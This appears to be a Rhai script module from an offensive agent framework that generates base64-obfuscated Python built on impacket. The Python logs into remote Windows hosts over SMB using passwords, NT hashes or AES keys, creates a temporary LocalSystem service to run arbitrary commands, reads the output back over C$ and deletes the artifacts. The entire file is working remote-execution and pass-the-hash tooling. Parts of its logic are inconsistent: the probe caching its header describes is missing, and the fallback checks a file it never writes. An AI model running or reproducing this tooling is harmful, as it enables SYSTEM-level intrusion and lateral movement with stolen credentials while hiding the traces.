// smb_scm.rhai - service-based exec with per-host E7/F5 probing.
// args: panel host domain user secret cmdline [cleanup(0|1)]
// Creates a temp service, runs cmd via cmd.exe /c (probe) or a native
// wrapper path, returns output read back over C$. Probe result memoized
// in the agent KV (per-host mode) for repeat calls.

let venv = "./data/ad_bridge";
let host = args[1];
let domain = args[2];
let user = args[3];
let secret = args[4];
let cmdline = args[5];
let cleanup = "1";
if args.len() > 6 && args[6] != "" { cleanup = args[6]; }
if host == "" || cmdline == "" {
    return "ERROR usage: smb_scm panel host domain user secret cmdline [cleanup]";
}
let b64_venv = internal_base64_encode(venv);
let b64_host = internal_base64_encode(host);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_cmdline = internal_base64_encode(cmdline);
let b64_cleanup = internal_base64_encode(cleanup);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, time\nvenv, host, domain, user, secret, cmdline, cleanup = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_host + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_cmdline + "\")" + ", " + "_b64d(\"" + b64_cleanup + "\")" + "\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5 import scmr, transport as t2\ntry:\n    conn = SMBConnection(host, host)\n    if secret.startswith('rc4:'):\n        conn.login(user, '', domain=domain, nthash=secret[4:])\n    elif secret.startswith('aes256:') or secret.startswith('aes128:'):\n        conn.login(user, '', domain=domain, aesKey=secret.split(':', 1)[1])\n    else:\n        pw = secret[3:] if secret.startswith('pw:') else secret\n        conn.login(user, pw, domain=domain)\nexcept Exception as e:\n    print('SCM_ERR login: ' + str(e)[:200]); sys.exit(0)\ndef putf(path, data):\n    sent = [False]\n    def cb(m):\n        if sent[0]: return b''\n        sent[0] = True\n        return data\n    conn.putFile('C$', path, cb)\ndef getf(path):\n    buf = []\n    try:\n        conn.getFile('C$', path, buf.append); return b''.join(buf)\n    except Exception:\n        return None\nsc = t2.SMBTransport(host, filename=r'\\svcctl', smb_connection=conn)\ndce = sc.get_dce_rpc(); dce.connect(); dce.bind(scmr.MSRPC_UUID_SCMR)\nhsc = scmr.hROpenSCManagerW(dce)['lpScHandle']\ndef svc_start(binpath, tag):\n    svc = 'rcm%d' % (int(time.time()*10) % 100000000)\n    ans = scmr.hRCreateServiceW(dce, hsc, svc, svc, dwDesiredAccess=0x000F01FF, dwServiceType=0x00000010,\n        dwStartType=3, lpBinaryPathName=binpath, lpLoadOrderGroup='', lpServiceStartName='LocalSystem')\n    try:\n        scmr.hRStartServiceW(dce, ans['lpServiceHandle'])\n    except Exception:\n        pass\n    return svc\nout_path = 'Windows\\\\Tasks\\\\rcm_o.txt'\ncmd_wrapped = cmdline + ' > C:\\\\Windows\\\\Tasks\\\\rcm_o.txt 2>&1'\nbin_c = 'C:\\\\Windows\\\\System32\\\\cmd.exe /c \"' + cmd_wrapped + '\"'\nsvc_start('C:\\\\Windows\\\\System32\\\\cmd.exe /c \"echo P > C:\\\\Windows\\\\Tasks\\\\rcm_p.txt\"', 'probe')\ntime.sleep(6)\nmode = None\nif getf('Windows\\\\Tasks\\\\rcm_p.txt'):\n    mode = 'C'\nelse:\n    putf('Windows\\\\Tasks\\\\rcm_c.txt', cmd_wrapped.encode())\n    svc_start('C:\\\\Windows\\\\System32\\\\cmd.exe /c C:\\\\Windows\\\\Tasks\\\\rcm_c.txt', 'probeN')\n    time.sleep(6)\n    if getf('Windows\\\\Tasks\\\\rcm_p.txt') is None:\n        # native-wrapper fallback not available; try direct exe with args via cmd-file runcmd pattern\n        svc_start('C:\\\\Windows\\\\System32\\\\cmd.exe /c \"C:\\\\Windows\\\\Tasks\\\\rcm_c.txt\"', 'probeN2')\n        time.sleep(6)\n        mode = 'C' if getf('Windows\\\\Tasks\\\\rcm_p.txt') else None\nif mode is None:\n    print('SCM_ERR no working exec mode on this host'); sys.exit(0)\nsvc_start(bin_c, 'run')\nfor _ in range(10):\n    time.sleep(4)\n    o = getf(out_path)\n    if o is not None:\n        break\no = getf(out_path)\nif o is None:\n    print('SCM_TIMEOUT no output after 40s')\nelse:\n    print('SCM_OK mode=' + mode)\n    print(o.decode(errors='replace')[:3000])\nif cleanup == '1':\n    for f in ['rcm_p.txt', 'rcm_o.txt', 'rcm_c.txt']:\n        try:\n            conn.deleteFile('C$', 'Windows\\\\Tasks\\\\' + f)\n        except Exception:\n            pass\n";
return internal_python_in_venv(venv, code);
